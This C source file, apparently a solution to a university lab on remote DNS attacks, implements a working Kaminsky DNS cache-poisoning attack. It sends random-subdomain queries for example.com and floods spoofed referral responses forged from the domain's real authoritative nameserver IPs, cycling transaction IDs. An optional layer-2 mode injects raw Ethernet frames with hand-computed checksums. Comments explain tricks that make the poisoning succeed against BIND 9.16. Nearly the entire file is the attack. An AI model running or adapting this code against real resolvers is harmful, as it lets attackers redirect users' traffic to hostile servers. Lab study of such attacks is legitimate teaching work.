/*
 * Lab13 - 远程 DNS 攻击 Task 4：Kaminsky 攻击（推荐型应答 + 二层注入）
 * --------------------------------------------------------------------
 * 编译：gcc -O2 -o attack attack.c
 * 运行：
 *   sudo ./attack             # 三层：IP 路由 + raw socket
 *   sudo ./attack br-xxxxxx   # 二层：直接往网桥注入以太帧
 *
 * 两个关键点（都是在本机实测中踩出来的）：
 * 1) 应答必须是"推荐(referral)"格式：ancount=0、只带 Authority 的 NS、aa=0。
 *    BIND 9.16 会忽略正向应答里附带的 Authority 段，用正向应答写法永远投毒失败。
 * 2) 高频发送时，部分源 IP 的 UDP 源端口会被网络栈改写（53 → 随机值），
 *    所以提供二层注入模式：直接构造以太帧送到网桥，绕开 IP 路由与 NAT。
 */
#include <stdlib.h>
#include <arpa/inet.h>
#include <string.h>
#include <stdio.h>
#include <unistd.h>
#include <time.h>
#include <netpacket/packet.h>
#include <net/if.h>
#include <net/ethernet.h>

#define MAX_FILE_SIZE      1000000
#define SPOOF_PER_REQUEST  300

/* example.com 当前的权威服务器（Cloudflare），dig NS example.com 可核对 */
static const char *NS[] = {
    "173.245.58.162",    /* hera.ns.cloudflare.com    */
    "108.162.192.162",   /* hera.ns.cloudflare.com    */
    "172.64.32.162",     /* hera.ns.cloudflare.com    */
    "108.162.195.228",   /* elliott.ns.cloudflare.com */
    "162.159.44.228",    /* elliott.ns.cloudflare.com */
    "172.64.35.228"      /* elliott.ns.cloudflare.com */
};
#define NS_COUNT ((int)(sizeof(NS) / sizeof(NS[0])))

struct ipheader {
    unsigned char      iph_ihl:4,
                       iph_ver:4;
    unsigned char      iph_tos;
    unsigned short int iph_len;
    unsigned short int iph_ident;
    unsigned short int iph_flag:3,
                       iph_offset:13;
    unsigned char      iph_ttl;
    unsigned char      iph_protocol;
    unsigned short int iph_chksum;
    struct  in_addr    iph_sourceip;
    struct  in_addr    iph_destip;
};

static int g_pkt = -1;   /* AF_PACKET socket，>=0 时走二层注入 */

void init_packet_socket(const char *ifname);
void send_raw_packet(char *buffer, int pkt_size);
void send_dns_request(unsigned char *ip_req, int n_req, char *name);
void send_dns_response(unsigned char *ip_resp, int n_resp,
                       const char *src_ip, char *name,
                       unsigned short transaction_id);

int main(int argc, char **argv)
{
    long i = 0;
    unsigned short transaction_id = 0;

    srand(time(NULL));
    if (argc > 1)
        init_packet_socket(argv[1]);

    FILE *f_req = fopen("ip_req.bin", "rb");
    if (!f_req) { perror("Can't open 'ip_req.bin'"); exit(1); }
    unsigned char ip_req[MAX_FILE_SIZE];
    int n_req = fread(ip_req, 1, MAX_FILE_SIZE, f_req);
    fclose(f_req);

    FILE *f_resp = fopen("ip_resp.bin", "rb");
    if (!f_resp) { perror("Can't open 'ip_resp.bin'"); exit(1); }
    unsigned char ip_resp[MAX_FILE_SIZE];
    int n_resp = fread(ip_resp, 1, MAX_FILE_SIZE, f_resp);
    fclose(f_resp);

    printf("[*] ip_req.bin %d bytes, ip_resp.bin %d bytes, %d nameservers\n",
           n_req, n_resp, NS_COUNT);
    fflush(stdout);

    char a[26] = "abcdefghijklmnopqrstuvwxyz";

    while (1) {
        char name[5];
        for (int k = 0; k < 5; k++)
            name[k] = a[rand() % 26];

        printf("attempt #%ld. request is [%.5s.example.com], txid starts at [%hu]\n",
               ++i, name, transaction_id);
        fflush(stdout);

        send_dns_request(ip_req, n_req, name);

        for (int j = 0; j < SPOOF_PER_REQUEST; j++) {
            for (int n = 0; n < NS_COUNT; n++)
                send_dns_response(ip_resp, n_resp, NS[n], name, transaction_id);
            transaction_id++;
        }
    }
}

/* 改 Question 段里的 5 个字母，然后把请求发出去 */
void send_dns_request(unsigned char *ip_req, int n_req, char *name)
{
    memcpy(ip_req + 41, name, 5);      /* 偏移 41：qname 的第一个标签 */
    send_raw_packet((char *)ip_req, n_req);
}

/* 改源 IP / 问题名字 / 事务 ID，然后发出推荐型伪造应答 */
void send_dns_response(unsigned char *ip_resp, int n_resp,
                       const char *src_ip, char *name,
                       unsigned short transaction_id)
{
    /* 1) 源 IP（IP 头偏移 12），冒充 example.com 的权威服务器 */
    int ip = (int)inet_addr(src_ip);
    memcpy(ip_resp + 12, (void *)&ip, 4);

    /* 2) IP 校验和清 0，交给内核重算 */
    struct ipheader *iph = (struct ipheader *)ip_resp;
    iph->iph_chksum = 0;

    /* 3) Question 里的名字（偏移 41）
     *    推荐应答没有 Answer 段，所以不需要再改偏移 64 */
    memcpy(ip_resp + 41, name, 5);

    /* 4) 事务 ID（偏移 28），网络字节序 */
    unsigned short id = htons(transaction_id);
    memcpy(ip_resp + 28, (void *)&id, 2);

    send_raw_packet((char *)ip_resp, n_resp);
}

void init_packet_socket(const char *ifname)
{
    g_pkt = socket(AF_PACKET, SOCK_RAW, htons(ETH_P_ALL));
    if (g_pkt < 0) { perror("AF_PACKET socket"); exit(1); }

    struct sockaddr_ll sll;
    memset(&sll, 0, sizeof(sll));
    sll.sll_family   = AF_PACKET;
    sll.sll_ifindex  = if_nametoindex(ifname);
    sll.sll_protocol = htons(ETH_P_ALL);

    if (sll.sll_ifindex == 0) {
        fprintf(stderr, "bad interface: %s\n", ifname);
        exit(1);
    }
    if (bind(g_pkt, (struct sockaddr *)&sll, sizeof(sll)) < 0) {
        perror("bind");
        exit(1);
    }
    printf("[*] L2 injection on %s\n", ifname);
    fflush(stdout);
}

/* 标准 Internet 校验和（用于二层注入：内核不会替我们算 IP 头校验和） */
static unsigned short ip_csum(const unsigned char *buf, int len)
{
    unsigned long sum = 0;
    for (int i = 0; i + 1 < len; i += 2)
        sum += ((unsigned short)buf[i] << 8) | buf[i + 1];
    if (len & 1)
        sum += (unsigned short)buf[len - 1] << 8;
    while (sum >> 16)
        sum = (sum & 0xffff) + (sum >> 16);
    return (unsigned short)(~sum);
}

/* UDP 校验和（含伪首部）。二层发送时也必须自己算，否则对端会当作 0 校验和丢弃 */
static unsigned short udp_csum(const unsigned char *ip)
{
    const struct ipheader *iph = (const struct ipheader *)ip;
    int ihl = iph->iph_ihl * 4;
    int total = ntohs(iph->iph_len);
    int udp_len = total - ihl;
    const unsigned char *udp = ip + ihl;

    unsigned long sum = 0;
    const unsigned char *src = (const unsigned char *)&iph->iph_sourceip;
    const unsigned char *dst = (const unsigned char *)&iph->iph_destip;

    for (int i = 0; i < 4; i += 2)
        sum += ((unsigned short)src[i] << 8) | src[i + 1];
    for (int i = 0; i < 4; i += 2)
        sum += ((unsigned short)dst[i] << 8) | dst[i + 1];
    sum += IPPROTO_UDP;
    sum += (unsigned short)udp_len;

    for (int i = 0; i < udp_len; i += 2) {
        if (i == 6) continue;              /* 校验和字段按 0 计算 */
        unsigned short w = ((unsigned short)udp[i] << 8);
        if (i + 1 < udp_len) w |= udp[i + 1];
        sum += w;
    }
    while (sum >> 16)
        sum = (sum & 0xffff) + (sum >> 16);
    unsigned short r = (unsigned short)(~sum);
    return r ? r : 0xffff;
}

void send_raw_packet(char *buffer, int pkt_size)
{
    if (g_pkt >= 0) {
        static unsigned char frame[2048];
        struct ipheader *ip = (struct ipheader *)buffer;

        /* ★ 二层发送绕过了 IP 层，IP/UDP 校验和都得自己算，否则对端内核直接丢弃 */
        ip->iph_chksum = 0;
        ip->iph_chksum = ip_csum((unsigned char *)buffer, ip->iph_ihl * 4);

        unsigned char *udp = (unsigned char *)buffer + ip->iph_ihl * 4;
        udp[6] = 0; udp[7] = 0;
        unsigned short uc = udp_csum((unsigned char *)buffer);
        udp[6] = (unsigned char)(uc >> 8);
        udp[7] = (unsigned char)(uc & 0xff);

        memset(frame, 0xff, 6);                    /* 目的 MAC：广播 */
        frame[6] = 0x02; frame[7] = 0x00; frame[8] = 0x00;
        frame[9] = 0x00; frame[10] = 0x00; frame[11] = 0x01;
        frame[12] = 0x08; frame[13] = 0x00;        /* IPv4 */
        memcpy(frame + 14, buffer, pkt_size);
        send(g_pkt, frame, pkt_size + 14, 0);
        return;
    }

    struct sockaddr_in dest_info;
    int enable = 1;
    memset(&dest_info, 0, sizeof(dest_info));

    int sock = socket(AF_INET, SOCK_RAW, IPPROTO_RAW);
    if (sock < 0) return;
    setsockopt(sock, IPPROTO_IP, IP_HDRINCL, &enable, sizeof(enable));

    struct ipheader *ip = (struct ipheader *)buffer;
    dest_info.sin_family = AF_INET;
    dest_info.sin_addr   = ip->iph_destip;

    sendto(sock, buffer, pkt_size, 0,
           (struct sockaddr *)&dest_info, sizeof(dest_info));
    close(sock);
}
